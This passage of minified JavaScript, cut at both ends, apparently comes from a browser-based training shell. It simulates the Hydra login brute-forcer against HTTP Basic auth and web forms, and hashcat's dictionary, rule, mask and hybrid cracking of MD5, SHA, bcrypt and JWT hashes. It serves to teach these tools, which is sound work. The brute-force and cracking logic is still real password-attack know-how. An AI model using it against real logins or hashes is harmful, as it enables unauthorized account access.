`),e.out(`[DATA] max ${X} task${X>1?"s":""} per ${Z.length} server${Z.length>1?"s":""}, overall ${X*Z.length} task${X*Z.length>1?"s":""}, ${x} login ${x===1?"try":"tries"}${s.C?"":` (l:${y.length}/p:${Math.round(x/y.length)})`}, ~${Math.ceil(x/X)} ${Math.ceil(x/X)===1?"try":"tries"} per task
`);let Y=_?(()=>{try{return new RegExp(_.text)}catch{return null}})():null,H=[],F=new Pt(e),V=0,ne=0,J=!1,ce=null,Q=S?"https":"http";for(let[v,E]of Z){if(J)break;ne=0;let I=`${Q}://${v}${E===(S?443:80)?"":":"+E}`;e.out(`[DATA] attacking ${i}${S&&p[1]==="http"?"s":""}://${v}:${E}${m?h:h??"/"}
`);let b=(e.sh.vars?.HYDRA_PROXY_HTTP??"")||void 0,$=new Ye(e,{via:"hydra",ua:m?"Mozilla/5.0 (Hydra)":"Mozilla/4.0 (Hydra)",proxy:b,insecure:!0,timeout:+(s.w??32),threads:X,gzip:!1,delay:(s.c?+s.c:+(s.W??0))*1e3});X===1&&!s.c&&m&&($.o.delay=0);let w=new Set,A=[],j=0,D=null,ue=6e4,re=(L,K,d)=>L.split("^USER64^").join(it(ze(K))).split("^PASS64^").join(it(ze(d))).split("^USER^").join(K).split("^PASS^").join(d),G=L=>encodeURIComponent(L).replace(/%20/g,"+").replace(/[!'()*]/g,K=>"%"+K.charCodeAt(0).toString(16).toUpperCase()),te=async(L,K)=>{if(!m){let k=await $.send({method:p[2].toUpperCase(),url:Ve(I,h||"/")??I,headers:[["Connection","close"],["Authorization","Basic "+it(ze(`${L}:${K}`))]]});return k.ok?k.status===401?(/basic/i.test(k.headers.get("www-authenticate")??"basic")||(D??=`[ERROR] the target asks for ${k.headers.get("www-authenticate").split(" ")[0]} authentication, only Basic is simulated here
`),{x:k}):k.status>=200&&k.status<400?{hit:!0,x:k}:(D??=`[WARNING] Unusual return code: ${k.status} for ${L}:${K}
`,{x:k}):{err:k.error}}let d=new Ht(e.sh.now);$.o.jar=d;let T=Ve(I,_.url);if(!_.skip){let k=await $.send({url:Ve(I,_.ck??_.url.split("?")[0])});if(!k.ok)return{err:k.error}}let a=re(_.body,G(L),G(K)),r=[..._.H.map(([k,ee])=>[k,re(ee,L,K)])],l=p[2]==="get",f=re(T,G(L),G(K)),g=await $.send(l?{url:f+(f.includes("?")?"&":"?")+a,headers:r}:{method:"POST",url:f,body:a,headers:[["Content-Type","application/x-www-form-urlencoded"],...r]}),z=g;if(_.text==="302"&&_.want)return{hit:g.ok&&g.status>=300&&g.status<400,x:g};let W="",le=0;for(;g.ok;){W+=[...g.headers].map(([ee,ie])=>`${ee}: ${ie}
`).join("")+g.text;let k=g.status>=300&&g.status<400&&g.headers.get("location");if(!k||le++>7||(f=Ve(f,k),!/^https?:/.test(f??"")))break;g=await $.send({url:f})}if(!g.ok)return{err:g.error};z.status===401&&(D??=`[ERROR] the target is using HTTP auth, not a web form, received HTTP error code 401. Use module "http${S?"s":""}-get" instead.
`);let ve=Y?Y.test(W):W.includes(_.text);return{hit:_.want?ve:!ve,x:z}};try{for(let L=0;L<x&&!J;L+=X){let K=O.slice(L,L+X);for(let[d,[T,a]]of K.entries()){if(w.has(T)){ne++;continue}s.V&&e.out(`[ATTEMPT] target ${v} - login "${T}" - pass "${a}" - ${ne+1} of ${x} [child ${d}] (0/0)
`);let r=await te(T,a);if(ne++,D&&!s.said&&(s.said=!0,e.out(D)),r.err){if(j++,s.q||e.err(`[ERROR] ${r.err.code==="dns"?`could not resolve address: ${v}`:`Child with pid ${7200+j*7} terminating, can not connect`}
`),r.err.code==="dns"){L=x;break}if(j>=3){e.err(`[ERROR] all children were disabled due too many connection errors
`),L=x;break}continue}if(j=0,r.hit&&(r.x.keep(),A.push([T,a]),e.out(`[${E}][${i}] host: ${v}   login: ${T}   password: ${a}
`),H.push({port:E,service:i,host:v,login:T,password:a}),s.f||s.F)){e.out(`[STATUS] attack finished for ${v} (valid pair found)
`),s.F&&(J=!0),L=x;break}if($.elapsed>ue){let l=$.elapsed/6e4,f=ne/l;e.out(`[STATUS] ${f.toFixed(2)} tries/min, ${ne} tries in ${String(Math.floor(l/60)).padStart(2,"0")}:${String(Math.floor(l%60)).padStart(2,"0")}h, ${x-ne} to do in ${String(Math.floor((x-ne)/f/60)).padStart(2,"0")}:${String(Math.ceil((x-ne)/f)%60).padStart(2,"0")}h, ${X} active
`),ue=$.elapsed+6e4}}for(let[d]of A)w.add(d)}}catch(L){if(!(L instanceof ht))throw L;ce=L,e.err(`The session file ./hydra.restore was not written, because -R is not simulated here.
`),J=!0}A.length&&V++,s.count=(s.count??0)+A.length,$.n>$.errors?s.fine=(s.fine??0)+1:j&&j<3&&e.err(`[ERROR] all children were disabled due too many connection errors
`)}let c=s.count??0;if(c>=3&&c===O.length&&x>2&&e.out(`[WARNING] every try was "right". Check the condition: probably the page or the text is wrong
`),e.out(`${s.fine??0} of ${Z.length} target${Z.length>1?"s":""} ${c?"successfully ":""}completed, ${c} valid password${c>1?"s":""} found
Hydra (simulated) finished at ${Ze("%Y-%m-%d %H:%M:%S",e.sh.now())}
`),s.o&&Ie(e,s.o,s.b==="json"?JSON.stringify({generator:{software:"Hydra",version:"v9.5"},results:H,success:!0,quantityfound:c},null,1)+`
`:`# Hydra v9.5 run at ${Ze("%Y-%m-%d %H:%M:%S",e.sh.now())} on ${Z.map(v=>v[0]).join()} ${i} (hydra ${o.join(" ")})
${H.map(v=>`[${v.port}][${v.service}] host: ${v.host}   login: ${v.login}   password: ${v.password}
`).join("")}`),e.sh.note("hydra",c),ce)throw ce;return s.fine?0:255}var Pr=(e,t)=>{let s=new Uint8Array(e.length+t.length);return s.set(e),s.set(t,e.length),s},An=(e,t)=>({read:s=>new RegExp(`^[0-9a-f]{${t}}$`,"i").test(s)?{h:s.toLowerCase(),salt:""}:null,make:s=>Bt(e(s))}),Ms=(e,t,s)=>({salted:!0,read:n=>{let o=new RegExp(`^([0-9a-f]{${t}}):(.*)$`,"i").exec(n);return o?{h:o[1].toLowerCase(),salt:o[2]}:null},make:(n,o)=>Bt(e(s?Pr(n,$t(o)):Pr($t(o),n)))}),Ur=e=>({salted:!0,slow:!0,read:t=>{let s=Uo(t);return s&&s.id===e?{h:t,salt:s.salt??t,cost:s.cost,k:s}:null}}),da={salted:!0,read:e=>{let t=/^([\w-]+)\.([\w-]+)\.([\w-]+)$/.exec(e);if(!t)return null;let s;try{s=JSON.parse(new TextDecoder().decode(Vt(t[1]))).alg}catch{return null}let n={HS256:"sha256",HS384:"sha384",HS512:"sha512"}[s];return n?{h:e,salt:`${t[1]}.${t[2]}`,f:n,sig:Bt(Vt(t[3]))}:null},test:(e,t)=>Bt(mn(t.f,e,$t(t.salt)))===t.sig},Qe={0:["MD5","Raw-MD5","MD5 256/256 AVX2 8x3","Raw Hash",62e7,An(hn,32)],100:["SHA1","Raw-SHA1","SHA1 256/256 AVX2 8x","Raw Hash",31e7,An(Ls,40)],1400:["SHA2-256","Raw-SHA256","SHA256 256/256 AVX2 8x","Raw Hash",142e6,An(Ns,64)],1700:["SHA2-512","Raw-SHA512","SHA512 256/256 AVX2 4x","Raw Hash",51e6,An(Po,128)],10:["md5($pass.$salt)","dynamic_1","md5($p.$s) 256/256 AVX2 8x3","Raw Hash salted and/or iterated",59e7,Ms(hn,32,!0)],20:["md5($salt.$pass)","dynamic_4","md5($s.$p) 256/256 AVX2 8x3","Raw Hash salted and/or iterated",33e7,Ms(hn,32,!1)],110:["sha1($pass.$salt)","dynamic_25","sha1($p.$s) 256/256 AVX2 8x1","Raw Hash salted and/or iterated",3e8,Ms(Ls,40,!0)],120:["sha1($salt.$pass)","dynamic_24","sha1($s.$p) 256/256 AVX2 8x1","Raw Hash salted and/or iterated",22e7,Ms(Ls,40,!1)],1410:["sha256($pass.$salt)","dynamic_62","sha256($p.$s) 256/256 AVX2 8x","Raw Hash salted and/or iterated",14e7,Ms(Ns,64,!0)],1420:["sha256($salt.$pass)","dynamic_61","sha256($s.$p) 256/256 AVX2 8x","Raw Hash salted and/or iterated",12e7,Ms(Ns,64,!1)],3200:["bcrypt $2*$, Blowfish (Unix)","bcrypt","Blowfish 32/64 X3","Operating System",61e3,Ur("bcrypt")],1600:["Apache $apr1$ MD5, md5apr1, MD5 (APR)","md5crypt","crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3]","FTP, HTTP, SMTP, LDAP Server",92e6,Ur("md5crypt")],16500:["JWT (JSON Web Token)","HMAC-SHA256","password is key, SHA256 256/256 AVX2 8x","Network Protocol",21e6,da]},Hr=(e,t)=>Qe[e][4]/(t.cost??1),pa=e=>Object.keys(Qe).find(t=>Qe[t][1].toLowerCase()===e.toLowerCase()),Ln=e=>{let t=/^\$HEX\[([0-9a-f]*)\]$/i.exec(e);return t?Uint8Array.from(t[1].match(/../g)??[],s=>parseInt(s,16)):$t(e)},qr=e=>{let t="0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ".indexOf(e);return t<0?null:t},Mr=e=>e===e.toLowerCase()?e.toUpperCase():e.toLowerCase(),fa={T:1,D:1,p:1,$:1,"^":1,"'":1,"@":1,z:1,Z:1,"<":1,">":1,_:1,"!":1,"/":1,"(":1,")":1,e:1,x:2,O:2,i:2,o:2,s:2,"*":2,"%":2},ha=":lucCtrdf{}[]qkKE";function Dr(e){let t=[];for(let s=0;s<e.length;s++){let n=e[s];if(n===" "||n==="	")continue;if(ha.includes(n)){t.push([n]);continue}let o=fa[n];if(!o)return null;let u=e.slice(s+1,s+1+o);if(u.length<o)return null;t.push([n,...u]),s+=o}return t}function Fr(e,t){let s=t;for(let[n,o,u]of e){let i=o===void 0?0:qr(o),h=u===void 0?0:qr(u);switch(n){case":":break;case"l":s=s.toLowerCase();break;case"u":s=s.toUpperCase();break;case"c":s=s.slice(0,1).toUpperCase()+s.slice(1).toLowerCase();break;case"C":s=s.slice(0,1).toLowerCase()+s.slice(1).toUpperCase();break;case"t":s=[...s].map(Mr).join("");break;case"T":i<s.length&&(s=s.slice(0,i)+Mr(s[i])+s.slice(i+1));break;case"r":s=[...s].reverse().join("");break;case"d":s+=s;break;case"f":s+=[...s].reverse().join("");break;case"p":s=s.repeat(i+1);break;case"{":s=s.slice(1)+s.slice(0,1);break;case"}":s=s.slice(-1)+s.slice(0,-1);break;case"$":s+=o;break;case"^":s=o+s;break;case"[":s=s.slice(1);break;case"]":s=s.slice(0,-1);break;case"D":s=s.slice(0,i)+s.slice(i+1);break;case"x":s=i<s.length?s.slice(i,i+h):s;break;case"O":s=s.slice(0,i)+s.slice(i+h);break;case"i":i<=s.length&&(s=s.slice(0,i)+u+s.slice(i));break;case"o":i<s.length&&(s=s.slice(0,i)+u+s.slice(i+1));break;case"'":s=s.slice(0,i);break;case"s":s=s.split(o).join(u);break;case"@":s=s.split(o).join("");break;case"z":s=s.slice(0,1).repeat(i)+s;break;case"Z":s+=s.slice(-1).repeat(i);break;case"q":s=[...s].map(q=>q+q).join("");break;case"k":s=(s[1]??"")+(s[0]??"")+s.slice(2);break;case"K":s=s.slice(0,-2)+(s.at(-1)??"")+(s.at(-2)??"");break;case"*":if(i<s.length&&h<s.length){let q=[...s];[q[i],q[h]]=[q[h],q[i]],s=q.join("")}break;case"E":s=s.toLowerCase().replace(/(^| )(\w)/g,q=>q.toUpperCase());break;case"e":s=s.toLowerCase().split(o).map(q=>q.slice(0,1).toUpperCase()+q.slice(1)).join(o);break;case"<":if(s.length>i)return null;break;case">":if(s.length<i)return null;break;case"_":if(s.length!==i)return null;break;case"!":if(s.includes(o))return null;break;case"/":if(!s.includes(o))return null;break;case"(":if(s[0]!==o)return null;break;case")":if(s.at(-1)!==o)return null;break;case"%":if(s.split(u).length-1<i)return null;break}s.length>256&&(s=s.slice(0,256))}return s}var _r=[":","l","u","c","r","d","t","c r",..."1234567890!".split("").flatMap(e=>[`$${e}`,`c $${e}`]),...["12","123","1234","01","99","2023","2024","2025","2026","!1","1!","123!","2025!","2026!","#1"].flatMap(e=>{let t=[...e].map(s=>"$"+s).join(" ");return[t,`c ${t}`]}),"sa@","se3","si1","so0","ss$","sa@ se3 si1 so0","c sa@","c so0","c sa@ $1","c sa@ $1 $2 $3","c so0 $1","c so0 $1 $2 $3","^1","^1 ^2 ^3","$s","]","[","c $_","c $."],Wr={"/usr/share/hashcat/rules/common.rule":`# The changes that people make most often: a capital letter, a number, a year, a sign at the end, letters as numbers.
# Shell School. Own collection. The original program brings files such as best64.rule and rockyou-30000.rule.
${_r.join(`
`)}
`,"/usr/share/hashcat/rules/years.rule":`# A year at the end, with and without a sign
${Array.from({length:28},(e,t)=>2e3+t).flatMap(e=>[[...String(e)].map(t=>"$"+t).join(" "),"c "+[...String(e)].map(t=>"$"+t).join(" "),"c "+[...String(e)].map(t=>"$"+t).join(" ")+" $!"]).join(`
`)}
`},is={l:"abcdefghijklmnopqrstuvwxyz",u:"ABCDEFGHIJKLMNOPQRSTUVWXYZ",d:"0123456789",h:"0123456789abcdef",H:"0123456789ABCDEF",s:" !\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~"};is.a=is.l+is.u+is.d+is.s;function Br(e,t={}){let s=[],n=o=>{let u="";for(let i=0;i<o.length;i++)o[i]==="?"?(i++,u+=o[i]==="?"?"?":t[o[i]]??is[o[i]]??""):u+=o[i];return[...new Set(u)].join("")};for(let o=0;o<e.length;o++){if(e[o]!=="?"){s.push(e[o]);continue}let u=e[++o];if(u==="?")s.push("?");else if(t[u])s.push(n(t[u]));else if(is[u])s.push(is[u]);else return null}return s.size=s.reduce((o,u)=>o*u.length,1),s}function*so(e){let t=e.map(()=>0);if(e.length)for(;;){yield t.map((n,o)=>e[o][n]).join("");let s=0;for(;s<e.length&&++t[s]===e[s].length;)t[s++]=0;if(s===e.length)return}}var Gr=4e5;async function zr(e,t,s,n,o){let u=Qe[t][5],i=s.slice(),h=0,q=!1,p="",S=u.salted?null:new Map(i.map(O=>[O.h,O])),m=Date.now(),P=Date.now();for(let O of n){if(h>=Gr){q=!0;break}if(h++,p=O,S){let y=u.make(Ln(O)),C=S.get(y);if(C&&(S.delete(y),await o(C,O,h),!S.size)){i=[];break}}else for(let y of[...i])(u.slow?gn.has(y.h)?gn.get(y.h)===O||t==="3200"&&O.length>=72&&gn.get(y.h).slice(0,72)===O.slice(0,72):qo(Ln(O),y.h):u.test?u.test(Ln(O),y):u.make(Ln(O),y.salt)===y.h)&&(i=i.filter(N=>N!==y),await o(y,O,h));if(!S&&!i.length)break;if(Date.now()-m>40&&(await e.wait(0),m=Date.now(),m-P>45e3)){q=!0;break}}return{n:h,over:q,last:p,left:S?S.size:i.length}}var Xr=(e,t)=>{let s=new Map;for(let n of(e.vfs.tryGet(t)?.data??"").split(`
`)){let o=n.lastIndexOf(":");o>0&&s.set(n.slice(0,o),n.slice(o+1))}return s},Jr=(e,t,s)=>{It(e,t.slice(0,t.lastIndexOf("/"))),e.vfs.write(t,(e.vfs.tryGet(t)?.data??"")+s.map(n=>n+`
`).join(""),e.who)},no=(e,t)=>Qe[e][5].salted&&!Qe[e][5].slow&&e!=="16500"?`${t.h}:${t.salt}`:t.h,ma=`Usage: hashcat [options]... hash|hashfile|hccapxfile [dictionary|mask|directory]...

- [ Options ] -

 Options Short / Long           | Type | Description                                          | Example
================================+======+======================================================+=======================
 -m, --hash-type                | Num  | Hash-type, references below (otherwise autodetect)   | -m 1000
 -a, --attack-mode              | Num  | Attack-mode, see references below                    | -a 3
 -V, --version                  |      | Print version                                        |
 -h, --help                     |      | Print help                                           |
     --quiet                    |      | Suppress output                                      |
     --force                    |      | Ignore warnings                                      |
 -o, --outfile                  | File | Define outfile for recovered hash                    | -o outfile.txt
     --username                 |      | Enable ignoring of usernames in hashfile             |
     --show                     |      | Compare hashlist with potfile; show cracked hashes   |
     --left                     |      | Compare hashlist with potfile; show uncracked hashes |
     --identify                 |      | Shows all supported algorithms for input hashes      | --identify my.hash
     --potfile-disable          |      | Do not write potfile                                 |
     --stdout                   |      | Do not crack a hash, instead print candidates only   |
 -r, --rules-file               | File | Multiple rules applied to each word from wordlists   | -r rules/common.rule
 -1, --custom-charset1          | CS   | User-defined charset ?1                              | -1 ?l?d?u
 -i, --increment                |      | Enable mask increment mode                           |
 -O, --optimized-kernel-enable  |      | Enable optimized kernels (limits password length)    |
 -w, --workload-profile         | Num  | Enable a specific workload profile                   | -w 3

- [ Hash modes ] -

      # | Name                                                       | Category
  ======+============================================================+======================================
${Object.entries(Qe).sort((e,t)=>e[0]-t[0]).map(([e,t])=>`${e.padStart(7)} | ${t[0].padEnd(58)} | ${t[3]}`).join(`
`)}

- [ Attack Modes ] -

  # | Mode
 ===+======
  0 | Straight
  1 | Combination
  3 | Brute-force
  6 | Hybrid Wordlist + Mask
  7 | Hybrid Mask + Wordlist

- [ Built-in Charsets ] -

  ? | Charset
 ===+=========
  l | abcdefghijklmnopqrstuvwxyz [a-z]
  u | ABCDEFGHIJKLMNOPQRSTUVWXYZ [A-Z]
  d | 0123456789                 [0-9]
  h | 0123456789abcdef           [0-9a-f]
  s |  !"#$%&'()*+,-./:;<=>?@[\\]^_\`{|}~
  a | ?l?u?d?s

Only these hash modes are simulated here.
`;async function Vr(e){let{o:t,rest:s}=lt(e.args,{"m|hash-type":"str","a|attack-mode":"str","V|version":"bool","h|help":"bool",quiet:"bool",force:"bool","o|outfile":"str",username:"bool",show:"bool",left:"bool",identify:"bool","potfile-disable":"bool","potfile-path":"str",stdout:"bool","r|rules-file":"many","1|custom-charset1":"str","2|custom-charset2":"str","3|custom-charset3":"str","4|custom-charset4":"str","i|increment":"bool","increment-min":"int","increment-max":"int","O|optimized-kernel-enable":"bool","w|workload-profile":"str",status:"bool","status-timer":"int","d|backend-devices":"str",D:"str","I|backend-info":"bool",session:"str",restore:"bool","b|benchmark":"bool","l|limit":"int","s|skip":"int","n|kernel-accel":"int",u:"int",T:"int","self-test-disable":"bool","logfile-disable":"bool",runtime:"int","outfile-format":"str",separator:"str","example-hashes":"bool","hash-info":"bool"},{on:(a,r)=>new ye(a==="value"?`hashcat: option requires an argument -- '${r}'
Invalid argument specified.`:`hashcat: ${/^--/.test(r)?`unrecognized option '${r}'`:`invalid option -- '${r.slice(1)}'`}
Invalid argument specified.`,255),neg:/(?!)/});if(t.version)return e.out(`v6.2.6
`),0;if(t.help)return e.out(ma),0;if(t.restore||t.benchmark||t["backend-info"]||t["example-hashes"]||t["hash-info"])throw new ye(`hashcat: --${t.restore?"restore":t.benchmark?"benchmark":t["backend-info"]?"backend-info":"example-hashes"} is not simulated here`,255);let n=t["attack-mode"]??"0";if(!/^[01367]$/.test(n))return e.err(`Invalid attack mode (-a) value specified.
`),255;if(!s.length&&!t.stdout)return e.out(`Usage: hashcat [options]... hash|hashfile|hccapxfile [dictionary|mask|directory]...

Try --help for more help.
`),255;let o=t["hash-type"]??null;if(o!==null&&!/^\d+$/.test(o))return e.err(`The specified parameter cannot be used as a number: --hash-type
`),255;if(o!==null&&!Qe[o])return e.err(`hashcat: the hash mode ${o} is not simulated here. Known: ${Object.keys(Qe).join(", ")}
`),255;let u={};for(let a of[1,2,3,4])t["custom-charset"+a]&&(u[a]=t["custom-charset"+a].replace(/\?([ludhHsa])/g,(r,l)=>is[l]));let i=t.stdout?s:s.slice(1),h=t.quiet,q=a=>{h||e.out(a)},p=[];for(let a of t["rules-file"]??[]){let r=xe(e,a);if(r===null)return e.err(`${a}: ${tt(e,a)==="permission denied"?"Permission denied":"No such file or directory"}
`),255;let l=[];if(Pe(r).forEach((f,g)=>{if(f=f.trim(),!f||f[0]==="#")return;let z=Dr(f);z?l.push(z):e.err(`Skipping invalid or unsupported rule in file ${a} on line ${g+1}: ${f}
`)}),!l.length)return e.err(`No valid rules left.
`),255;p.push(l)}let S=p.reduce((a,r)=>a.flatMap(l=>r.map(f=>[...l,...f])),[[]]);if(p.length&&n!=="0")return e.err(`Use of -r/--rules-file and -g/--rules-generate requires attack mode 0 or 9.
`),255;let m=a=>{let r=xe(e,a);if(r===null)throw e.err(`${a}: ${tt(e,a)==="is a directory"?"is a directory, name one file":"No such file or directory"}
`),new ye("",255);let l=Pe(r);return l.bytes=r.length,l},P=a=>{let r=Br(a,u);if(!r)throw e.err(`Syntax error in mask: ${a}
`),new ye("",255);return r},O,y="",C=0,N="",Z=null;if(n==="0"){if(!i.length&&!t.stdout&&e.stdin==null&&!t.show&&!t.left&&!t.identify)return e.err(`
Starting attack in stdin mode...

No words came through a pipe. Name a word list: hashcat -m 0 hashes.txt /usr/share/wordlists/passwords.txt
`),255;let a=i.length?i.map(l=>[l,m(l)]):[["stdin",Pe(e.stdin??"")]];Z=a,C=a.reduce((l,f)=>l+f[1].length,0)*S.length,y=`File (${a.map(l=>l[0]).join(", ")})`,O=function*(){for(let[,l]of a)for(let f of l)for(let g of S){let z=Fr(g,f);z!==null&&(yield z)}}}if(n==="1"){if(i.length!==2)return e.err(`Usage: hashcat [options]... hash|hashfile|hccapxfile [dictionary|mask|directory]...
`),255;let[a,r]=i.map(m);C=a.length*r.length,y=`File (${i[0]}), Left Side`,O=function*(){for(let l of a)for(let f of r)yield l+f}}if(n==="3"){let a=[P(i[0]??"?l?l?l?l")];if(t.increment){let r=(i[0]??"?l?l?l?l").match(/\?.|[^?]/g);a=r.map((l,f)=>r.slice(0,f+1)).filter(l=>l.length>=(t["increment-min"]??1)&&l.length<=(t["increment-max"]??99)).map(l=>P(l.join("")))}C=a.reduce((r,l)=>r+l.size,0),y=`Mask (${i[0]??"?l?l?l?l"}) [${a.at(-1).length}]`,O=function*(){for(let r of a)yield*so(r)}}if(n==="6"||n==="7"){if(i.length!==2)return e.err(`Usage: hashcat [options]... hash|hashfile|hccapxfile [dictionary|mask|directory]...
`),255;let a=m(i[n==="6"?0:1]),r=P(i[n==="6"?1:0]);C=a.length*r.size,y=`File (${i[n==="6"?0:1]}), ${n==="6"?"Left":"Right"} Side`,O=function*(){for(let l of a)for(let f of so(r))yield n==="6"?l+f:f+l}}if(t.stdout){let a=0,r="";for(let l of O()){if(++a>1e5){e.err(`(This lab prints no more than 100000 candidates.)
`);break}r+=l+`
`}return e.out(r),0}let _=e.vfs.tryGet(e.abs(s[0]))?.t==="f",x=(_?Pe(xe(e,s[0])??""):[s[0]]).map(a=>a.trim()).filter(Boolean),U=a=>{if(!t.username)return[null,a];let r=a.indexOf(":");return r<0?[null,a]:[a.slice(0,r),a.slice(r+1)]},X=a=>Object.keys(Qe).filter(r=>Qe[r][5].read(a)),Y=a=>Ze("%a %b %e %H:%M:%S %Y",a),H=e.sh.now();if(t.identify){let a=[...new Set(x.flatMap(r=>X(U(r)[1])))].sort((r,l)=>r-l);return a.length?(e.out(`The following ${a.length} hash-mode${a.length>1?"s":""} match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
${a.map(r=>`${r.padStart(7)} | ${Qe[r][0].padEnd(58)} | ${Qe[r][3]}`).join(`
`)}

`),0):(e.out(`No hash-mode matches the structure of the input hash.
`),255)}if(!t.show&&!t.left&&q(`hashcat (v6.2.6) starting

`),o===null){let a=[...new Set(x.flatMap(r=>X(U(r)[1])))];if(a.length===1)[o]=a,t.show||q(`Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

${o} | ${Qe[o][0]} | ${Qe[o][3]}

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

`);else return e.out(a.length?`The following ${a.length} hash-modes match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
${a.map(r=>`${r.padStart(7)} | ${Qe[r][0].padEnd(58)} | ${Qe[r][3]}`).join(`
`)}

Please specify the hash-mode with -m [hash-mode].

`:`No hash-mode matches the structure of the input hash.

`),t.show||q(`Started: ${Y(H)}
Stopped: ${Y(e.sh.now())}
`),255}let F=[],V=new Map,ne=0;if(x.forEach((a,r)=>{let[l,f]=U(a),g=Qe[o][5].read(f);if(!g){ne++,ne<=5&&!t.show&&e.err(`Hash${_?`file '${s[0]}' on line ${r+1}`:` '${f.slice(0,60)}'`}${_?` (${f.length>30?f.slice(0,30)+"...":f})`:""}: ${Qe[o][5].salted&&!Qe[o][5].slow&&!f.includes(":")?"Separator unmatched":"Token length exception"}
`);return}let z=no(o,g);V.set(z,[...V.get(z)??[],l]),F.some(W=>no(o,W)===z)||F.push({...g,id:z})}),!F.length)return t.show||e.err(`
* Token length exception: ${ne}/${x.length} hashes
  This error happens if the wrong hash type is specified, if the hashes are
  malformed, or if input is otherwise not as expected (for example, if the
  --username option is used but no username is present)

No hashes loaded.

Started: ${Y(H)}
Stopped: ${Y(e.sh.now())}
`),255;let J=t["potfile-path"]?e.abs(t["potfile-path"]):`${e.who.home}/.local/share/hashcat/hashcat.potfile`,ce=t["potfile-disable"]?new Map:Xr(e,J),Q=(a,r)=>(V.get(a)??[null]).map(l=>`${l?l+":":""}${a}:${r}`).join(`
`);if(t.show||t.left){let r=F.filter(l=>ce.has(l.id)===!!t.show).map(l=>(t.show?Q(l.id,ce.get(l.id)):l.id)+`
`).join("");return t.outfile?Ie(e,t.outfile,r):e.out(r),0}let c=F.filter(a=>!ce.has(a.id)),v=new Set(F.map(a=>a.salt)).size;if(q(`OpenCL API (OpenCL 3.0 PoCL 5.0+debian  Linux) - Platform #1 [The pocl project]
${"=".repeat(80)}
* Device #1: cpu, an ordinary computer with 8 cores, 14878/29820 MB (4096 MB allocatable), 8MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: ${o==="3200"?72:256}

`),!c.length)return q(`INFO: All hashes found as potfile and/or empty entries! Use --show to display them.

Started: ${Y(H)}
Stopped: ${Y(e.sh.now())}
`),0;F.length>c.length&&q(`INFO: Removed ${F.length-c.length} hash${F.length-c.length>1?"es":""} found as potfile entries.

`),q(`Hashes: ${F.length} digests; ${F.length} unique digests, ${v} unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
${n==="0"?`Rules: ${S.length}
`:""}
Optimizers applied:
* Zero-Byte
${Qe[o][5].slow?"":`* Early-Skip
`}${Qe[o][5].salted?"":`* Not-Salted
* Not-Iterated
`}${F.length===1?`* Single-Hash
`:""}${v===1?`* Single-Salt
`:""}${/^(0|100|1400|1700)$/.test(o)?`* Raw-Hash
`:""}
Watchdog: Temperature abort trigger disabled.

Host memory required for this attack: 2 MB

${Z?.[0][1].bytes!==void 0?Z.map(([a,r])=>`Dictionary cache built:
* Filename..: ${a}
* Passwords.: ${r.length}
* Bytes.....: ${r.bytes}
* Keyspace..: ${r.length*S.length}
* Runtime...: 0 secs

`).join(""):""}`);let E=Hr(o,c[0]),I=Qe[o][5].salted?new Set(c.map(a=>a.salt)).size:1,b=[],$="",w={n:0,left:c.length},A=function*(){for(let a of O())$||($=a),yield a},j=null,D=Math.min(2500,C*I/E*1e3);e.term?.erase&&D>150&&await e.wait(D*.6);try{w=await zr(e,o,c,A(),async(a,r)=>{b.push([a,r]),t.outfile||e.out(Q(a.id,r)+`
`),e.term?.erase&&await e.wait(60)})}catch(a){if(!(a instanceof ht))throw a;j=a}!t["potfile-disable"]&&b.length&&Jr(e,J,b.map(([a,r])=>`${a.id}:${r}`)),t.outfile&&Ie(e,t.outfile,(e.vfs.tryGet(e.abs(t.outfile))?.data??"")+b.map(([a,r])=>Q(a.id,r)+`
`).join("")),N=`${$} -> ${w.last??$}`;let ue=Math.max(0,Math.round(w.n*I/E));e.sh.net.web?.skip?.(ue*1e3);let re=w.left===0,G=j?"Quit":re?"Cracked":w.over?"Aborted (Runtime)":"Exhausted",te=(a,r)=>`${r?(100*a/r).toFixed(2):"0.00"}%`,L=a=>a>1e6?`${(a/1e6).toFixed(1)} MH/s`:a>1e3?`${(a/1e3).toFixed(1)} kH/s`:`${Math.round(a)} H/s`,K=a=>a<60?`${a} sec${a===1?"":"s"}`:a<3600?`${Math.floor(a/60)} min${a>=120?"s":""}, ${a%60} secs`:a<86400?`${Math.floor(a/3600)} hours, ${Math.floor(a/60)%60} mins`:a<315e5?`${Math.floor(a/86400)} days`:`${Math.floor(a/315e5)} years`,d=F.length-w.left,T=C*I;if(q(`
Session..........: hashcat
Status...........: ${G}
Hash.Mode........: ${o} (${Qe[o][0]})
Hash.Target......: ${_&&F.length>1?s[0]:F[0].id.length>63?F[0].id.slice(0,60)+"...":F[0].id}
Time.Started.....: ${Y(H)} (${K(ue)})
Time.Estimated...: ${Y(H+(w.over?T/E*1e3:ue*1e3))} (${w.over?K(Math.round(T/E)):"0 secs"})
Kernel.Feature...: ${t["optimized-kernel-enable"]?"Optimized":"Pure"} Kernel
Guess.${n==="3"?"Mask":"Base"}.......: ${n==="3"?y.replace(/^Mask \((.*)\) (\[\d+\])$/,"$1 $2"):y}
${p.length?`Guess.Mod........: Rules (${t["rules-file"].join(", ")})
`:""}Guess.Queue......: 1/1 (100.00%)
Speed.#1.........: ${L(E).padStart(12)} (${(.05+(c[0].cost??0)/100).toFixed(2)}ms) @ Accel:1024 Loops:${c[0].cost??1} Thr:1 Vec:8
Recovered........: ${d}/${F.length} (${te(d,F.length)}) Digests (total), ${b.length}/${F.length} (${te(b.length,F.length)}) Digests (new)
Progress.........: ${w.n*I}/${T} (${te(w.n*I,T)})
Rejected.........: 0/${w.n*I} (0.00%)
Restore.Point....: ${Math.ceil(w.n/S.length)}/${Math.ceil(C/S.length)} (${te(w.n,C)})
Restore.Sub.#1...: Salt:0 Amplifier:0-${S.length} Iteration:0-${c[0].cost??1}
Candidate.Engine.: Device Generator
Candidates.#1....: ${N}

